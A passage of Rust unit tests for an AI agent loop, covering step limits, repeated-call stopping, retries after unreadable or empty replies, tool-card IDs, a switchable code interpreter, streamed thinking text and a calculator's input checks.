        let mut llm = Script(VecDeque::from([call("1", "nope", json!({})), call("2", "nope2", json!({})), call("3", "nope3", json!({})), call("4", "nope4", json!({}))]), 0);
        let mut host = TestHost::new(true);
        let mut m = msgs();
        let o = run_agent(&mut llm, &mut host, &ws, Mode::Code, Posture::Ask, 20, &mut m).unwrap();
        assert_eq!(o.final_text, "final");
    }

    #[test]
    fn step_limit_forces_a_final_text_answer() {
        let (_d, ws) = setup();
        let many: VecDeque<LlmReply> = (0..50).map(|i| call(&i.to_string(), "list_dir", json!({"path": format!("d{i}")}))).collect();
        let mut llm = Script(many, 0);
        let mut host = TestHost::new(true);
        let mut m = msgs();
        let o = run_agent(&mut llm, &mut host, &ws, Mode::Chat, Posture::Ask, Mode::Chat.max_steps(), &mut m).unwrap();
        assert_eq!(o.final_text, "final");
        assert!(llm.1 <= Mode::Chat.max_steps() + 2);
    }

    /// Answers with tool calls while tools are offered, then (tools taken away) first an empty reply, then a real one.
    struct EmptyAtTheEnd(usize, Vec<bool>);
    impl Llm for EmptyAtTheEnd {
        fn complete(&mut self, _m: &[ChatMsg], tools: Option<&Value>, _d: &mut dyn FnMut(Delta)) -> Result<LlmReply, String> {
            self.1.push(tools.is_some());
            if tools.is_some() { self.0 += 1; return Ok(call(&self.0.to_string(), "list_dir", json!({"path": format!("d{}", self.0)}))); }
            Ok(if self.1.iter().filter(|t| !**t).count() == 1 { say("") } else { say("banana") })
        }
    }

    /// Like EmptyAtTheEnd, but the first reply without tools is only a tool call written as text.
    struct MarkupAtTheEnd(usize, usize);
    impl Llm for MarkupAtTheEnd {
        fn complete(&mut self, _m: &[ChatMsg], tools: Option<&Value>, _d: &mut dyn FnMut(Delta)) -> Result<LlmReply, String> {
            if tools.is_some() { self.0 += 1; return Ok(call(&self.0.to_string(), "list_dir", json!({"path": format!("d{}", self.0)}))); }
            self.1 += 1;
            Ok(if self.1 == 1 { say("<tool_call>{\"name\": \"web_search\", \"arguments\": {\"query\": \"x\"}}</tool_call>") } else { say("It is red.") })
        }
    }

    #[test]
    fn a_written_tool_call_after_the_tool_limit_counts_as_empty() {
        let (_d, ws) = setup();
        let mut llm = MarkupAtTheEnd(0, 0);
        let mut host = TestHost::new(true);
        let mut m = msgs();
        let o = run_agent(&mut llm, &mut host, &ws, Mode::Chat, Posture::Ask, Mode::Chat.max_steps(), &mut m).unwrap();
        assert_eq!(o.final_text, "It is red.");
    }

    /// First reply: the engine cannot parse the model's tool call; then a normal answer.
    struct BadThenGood(usize);
    impl Llm for BadThenGood {
        fn complete(&mut self, _m: &[ChatMsg], _t: Option<&Value>, _d: &mut dyn FnMut(Delta)) -> Result<LlmReply, String> {
            self.0 += 1;
            if self.0 == 1 { Err("500: The model produced output that does not match the expected peg-native format".into()) } else { Ok(say("done")) }
        }
    }

    #[test]
    fn an_unreadable_tool_call_is_asked_again_instead_of_stopping() {
        let (_d, ws) = setup();
        let mut llm = BadThenGood(0);
        let mut host = TestHost::new(true);
        let mut m = msgs();
        let o = run_agent(&mut llm, &mut host, &ws, Mode::Chat, Posture::Ask, Mode::Chat.max_steps(), &mut m).unwrap();
        assert_eq!(o.final_text, "done");
        assert_eq!(o.recoveries, 1);
    }

    #[test]
    fn an_empty_reply_after_the_tool_limit_is_asked_again_never_left_empty() {
        let (_d, ws) = setup();
        let mut llm = EmptyAtTheEnd(0, vec![]);
        let mut host = TestHost::new(true);
        let mut m = msgs();
        let o = run_agent(&mut llm, &mut host, &ws, Mode::Chat, Posture::Ask, Mode::Chat.max_steps(), &mut m).unwrap();
        assert_eq!(o.final_text, "banana", "the model was asked once more and answered");
        assert!(m.iter().any(|x| x.role == "user" && x.content.contains("No more tools now")));
    }

    #[test]
    fn repeating_the_same_call_is_stopped() {
        let (_d, ws) = setup();
        let rep: VecDeque<LlmReply> = (0..4).map(|i| call(&i.to_string(), "read_file", json!({"path":"a.txt"}))).chain([say("ok")]).collect();
        let mut llm = Script(rep, 0);
        let mut host = TestHost::new(true);
        let mut m = msgs();
        run_agent(&mut llm, &mut host, &ws, Mode::Code, Posture::Ask, 20, &mut m).unwrap();
        assert!(m.iter().any(|x| x.content.contains("already did this")));
    }

    #[test]
    fn repeated_model_call_ids_still_give_unique_card_ids() {
        let (_d, ws) = setup();
        // The model reuses "call_0" for different calls, as some templates do.
        let mut llm = Script(VecDeque::from([call("call_0", "read_file", json!({"path":"a.txt"})), call("call_0", "list_dir", json!({"path":"."})), say("ok")]), 0);
        let mut host = TestHost::new(true);
        run_agent(&mut llm, &mut host, &ws, Mode::Code, Posture::Ask, 20, &mut msgs()).unwrap();
        let ids: std::collections::BTreeSet<String> = host.events.iter().filter_map(|e| match e { StreamEvent::Tool { card } => Some(card.id.clone()), _ => None }).collect();
        assert_eq!(ids.len(), 2, "two different cards, not one overwritten: {ids:?}");
    }

    #[test]
    fn code_interpreter_is_called_through_the_host_and_can_be_switched_off() {
        struct CodeHost(TestHost, Vec<String>);
        impl Host for CodeHost {
            fn emit(&mut self, ev: &StreamEvent) { self.0.emit(ev) }
            fn approve(&mut self, c: &ToolCard) -> bool { self.0.approve(c) }
            fn cancelled(&self) -> bool { false }
            fn run_code(&mut self, code: &str) -> Result<String, String> { self.1.push(code.into()); Ok("=> 42".into()) }
            fn run_command(&mut self, _c: &str) -> Result<String, String> { Err("no".into()) }
            fn web_search(&mut self, _q: &str) -> Result<String, String> { Err("no".into()) }
            fn fetch_page(&mut self, _u: &str) -> Result<String, String> { Err("no".into()) }
        }
        let (_d, ws) = setup();
        let mut llm = Script(VecDeque::from([call("1", "run_code", json!({"code": "6*7"})), say("42")]), 0);
        let mut host = CodeHost(TestHost::new(true), vec![]);
        let mut m = msgs();
        let o = run_agent(&mut llm, &mut host, &ws, Mode::Chat, Posture::Ask, 3, &mut m).unwrap();
        assert_eq!(host.1, vec!["6*7"]);
        assert_eq!(o.final_text, "42");
        assert!(last_tool(&m).contains("42"));

        // switched off: the model's call is refused and never reaches the host
        let mut llm = Script(VecDeque::from([call("1", "run_code", json!({"code": "6*7"})), say("ok")]), 0);
        let mut host = CodeHost(TestHost::new(true), vec![]);
        let mut m = msgs();
        run_agent_with(&mut llm, &mut host, &ws, Mode::Chat, Posture::Ask, 3, ToolFlags { web: true, interpreter: false, ..ToolFlags::default() }, &mut m).unwrap();
        assert!(host.1.is_empty());
        assert!(last_tool(&m).contains("not available in this mode"));
    }

    #[test]
    fn thinking_text_is_streamed_as_its_own_event() {
        struct Thinker;
        impl Llm for Thinker {
            fn complete(&mut self, _m: &[ChatMsg], _t: Option<&Value>, on: &mut dyn FnMut(Delta)) -> Result<LlmReply, String> {
                on(Delta::Think("let me see... "));
                on(Delta::Think("2+2 is 4"));
                on(Delta::Text("4"));
                Ok(LlmReply { content: "4".into(), tool_calls: vec![], tokens: 3, ..Default::default() })
            }
        }
        let (_d, ws) = setup();
        let mut host = TestHost::new(true);
        run_agent(&mut Thinker, &mut host, &ws, Mode::Chat, Posture::Ask, 3, &mut msgs()).unwrap();
        let think: String = host.events.iter().filter_map(|e| match e { StreamEvent::Think { text } => Some(text.as_str()), _ => None }).collect();
        let said: String = host.events.iter().filter_map(|e| match e { StreamEvent::Token { text } => Some(text.as_str()), _ => None }).collect();
        assert_eq!(think, "let me see... 2+2 is 4");
        assert_eq!(said, "4");
    }

    #[test]
    fn calculator_works_and_rejects_garbage() {
        assert_eq!(eval_expr("2 + 3 * 4").unwrap(), 14.0);
        assert_eq!(eval_expr("(2+3)*4").unwrap(), 20.0);
        assert_eq!(eval_expr("2^3^2").unwrap(), 512.0);
        assert_eq!(eval_expr("-3 + 5").unwrap(), 2.0);
        assert!(eval_expr("1/0").is_err());
        assert!(eval_expr("system(1)").is_err());
        assert!(eval_expr("2 +").is_err());
    }
}
